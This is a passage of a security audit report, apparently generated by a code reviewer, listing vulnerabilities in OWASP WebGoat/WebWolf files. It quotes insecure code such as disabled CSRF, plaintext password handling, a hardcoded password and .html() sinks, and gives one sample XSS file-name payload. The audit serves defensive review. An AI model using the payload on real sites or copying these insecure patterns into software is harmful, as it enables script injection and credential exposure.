- **CWE**: CWE-79
- **Evidence**:
```java
String link = String.format("files/%s/%s", username, file.getName());
```
- **Explanation**: An attacker can upload a file whose name contains HTML/meta characters (e.g., `"><img src=x onerror=alert(1)>.html`). If the `files` template renders `name` or `link` unescaped, this becomes stored XSS against any user viewing the file listing. Requires template-level escaping to be absent; reported as a concrete weakness in the data flow from upload to view.

## src/main/java/org/owasp/webgoat/webwolf/MvcConfiguration.java

_No vulnerabilities found._

## src/main/java/org/owasp/webgoat/webwolf/WebSecurityConfig.java

### [HIGH] CSRF protection globally disabled
- **File**: `src/main/java/org/owasp/webgoat/webwolf/WebSecurityConfig.java:47`
- **CWE**: CWE-352
- **Evidence**:
```
.csrf(csrf -> csrf.disable())
```
- **Explanation**: All state-changing endpoints (e.g. `POST /files`, `/requests`) are CSRF-protected nowhere. Since authenticated sessions are cookie-based, an attacker can craft a cross-site page that triggers file uploads or other actions on behalf of a logged-in victim.

### [HIGH] Passwords stored/compared in plaintext (NoOpPasswordEncoder)
- **File**: `src/main/java/org/owasp/webgoat/webwolf/WebSecurityConfig.java:84-87`
- **CWE**: CWE-261
- **Evidence**:
```
@Bean
public NoOpPasswordEncoder passwordEncoder() {
  return (NoOpPasswordEncoder) NoOpPasswordEncoder.getInstance();
}
```
- **Explanation**: `NoOpPasswordEncoder` performs no hashing; user credentials are stored and compared in plaintext. Any database or log disclosure exposes all user passwords, violating password-storage requirements (e.g., use BCrypt).

### [MEDIUM] Unauthenticated public file upload endpoints
- **File`: `src/main/java/org/owasp/webgoat/webwolf/WebSecurityConfig.java:37-44`
- **CWE**: CWE-862
- **Evidence**:
```
auth.requestMatchers(
        HttpMethod.GET,
        "/fileupload/**",
        "/files/**",
        "/landing/**",
        "/PasswordReset/**")
    .permitAll();
auth.requestMatchers(HttpMethod.POST, "/files", "/requests").permitAll();
```
- **Explanation**: Anyone can POST to `/files` without authentication and subsequently GET uploaded content via `/files/**` unauthenticated. Combined with CSRF disabled, an attacker can upload arbitrary files to other users' mailboxes or abuse WebWolf as an anonymous file host, leading to denial of service and potential malicious content distribution.

## src/main/java/org/owasp/webgoat/webwolf/user/UserService.java

_No vulnerabilities found._

## src/main/resources/application-webgoat.properties

### [MEDIUM] Verbose error output exposes stack traces to users
- **File**: `src/main/resources/application-webgoat.properties:1`
- **CWE**: CWE-209
- **Evidence**:
```
spring.web.error.include-stacktrace=always
```
- **Explanation**: Always including stack traces in error responses leaks internal class names, file paths, library versions and potentially sensitive data (SQL, parameters) to any unauthenticated attacker, aiding exploitation of other vulnerabilities.

### [HIGH] Actuator `env` and `configprops` endpoints exposed unauthenticated
- **File**: `src/main/resources/application-webgoat.properties:82`
- **CWE**: CWE-200
- **Evidence**:
```
management.endpoints.web.exposure.include=env, health,configprops
```
- **Explanation**: Exposing the `env` and `configprops` actuator endpoints discards configuration secrets (keystore password, OAuth client secret, database connection strings — they are masked only if Spring Boot sanitization applies and in recent versions requires an additional property; values like `${WEBGOAT_KEYSTORE_PASSWORD:password}` structure are disclosed). An attacker reaching the application can enumerate credentials and internal endpoints to pivot further.

### [MEDIUM] SSL disabled by default; TLS relies on insecure default keystore password
- **File**: `src/main/resources/application-webgoat.properties:14`
- **CWE**: CWE-798
- **Evidence**:
```
server.ssl.key-store-password=${WEBGOAT_KEYSTORE_PASSWORD:password}
...
server.ssl.enabled=${WEBGOAT_SSLENABLED:false}
```
- **Explanation**: HTTPS is off by default (line 16) so sessions and credentials travel in cleartext. When TLS is enabled, the keystore password defaults to the hardcoded, publicly known value `password` committed to the repository (CWE-798), so the bundled private key is trivially recoverable and anyone can impersonate the service with its own certificate.

### [LOW] Health endpoint discloses full details
- **File**: `src/main/resources/application-webgoat.properties:81`
- **CWE**: CWE-200
- **Evidence**:
```
management.endpoint.health.show-details=always
```
- **Explanation**: Always showing health details reveals internal component names, database availability, versions and network topology to unauthenticated users, useful for reconnaissance.

## src/main/resources/lessons/jwt/js/jwt-refresh.js

### [MEDIUM] Hardcoded credentials in client-side JavaScript
- **File**: `src/main/resources/lessons/jwt/js/jwt-refresh.js:10`
- **CWE**: CWE-798
- **Evidence**:
```
data: JSON.stringify({user: user, password: "bm5nhSkxCXZkKRy4"})
```
- **Explanation**: The login password is embedded in the JS bundle served to every client, exposing valid credentials for the 'Jerry' account to anyone who can view the page source, allowing authentication bypass.
### [LOW] Tokens stored in localStorage (XSS token theft)
- **File**: `src/main/resources/lessons/jwt/js/jwt-refresh.js:13-14`
- **CWE**: CWE-522 / CWE-345
- **Evidence**:
```
localStorage.setItem('access_token', response['access_token']);
localStorage.setItem('refresh_token', response['refresh_token']);
```
- **Explanation**: JWT access and refresh tokens in localStorage are readable by any injected script; an XSS vulnerability would allow full session hijacking including token refresh. Prefer HttpOnly cookies.

## src/main/resources/webgoat/static/js/goatApp/view/LessonContentView.js

### [HIGH] DOM XSS via unescaped insertion of server response into feedback/output
- **File**: `src/main/resources/webgoat/static/js/goatApp/view/LessonContentView.js:171-181`
- **CWE**: CWE-79
- **Evidence**:
```js
renderFeedback: function (feedback) {
    var s = this.removeSlashesFromJSON(feedback);
    this.$curFeedback.html(polyglot.t(s) || "");
    ...
renderOutput: function (output) {
    var s = this.removeSlashesFromJSON(output);
    this.$curOutput.html(polyglot.t(s) || "");
```
- **Explanation**: `feedback` and `output` come straight from the AJAX response of the attack-form submission (line 113→114) and are inserted into the DOM with `.html()` without sanitization. Many lesson endpoints echo user-supplied input in `output` (e.g., reflected command/SQL/ELF output), so an attacker who can influence a lesson response — or a stored XSS payload submitted by another user in a shared instance — achieves arbitrary JavaScript execution in the victim's WebGoat session. Additionally, `removeSlashesFromJSON` strips backslashes, defeating any partial escaping of quotes, making the injection easier. Use `.text()` or sanitize with DOMPurify.

### [MEDIUM] Reflected content rendered with .html() enables stored XSS via lesson content
- **File**: `src/main/resources/webgoat/static/js/goatApp/view/LessonContentView.js:47`
- **CWE**: CWE-79
- **Evidence**:
```js
this.$el.find('.lesson-content').html(this.model.get('content'));
```
- **Explanation**: Lesson content fetched from the server is injected as raw HTML. If any lesson content path can be influenced by user input (e.g., lesson plans/plugins loaded dynamically, or content returned per-user), this becomes an XSS sink. Combined with `showTestParam` (line 216) which concatenates `param` into `.html()`, any caller passing URL-derived data yields direct reflected XSS in the WebGoat session context.
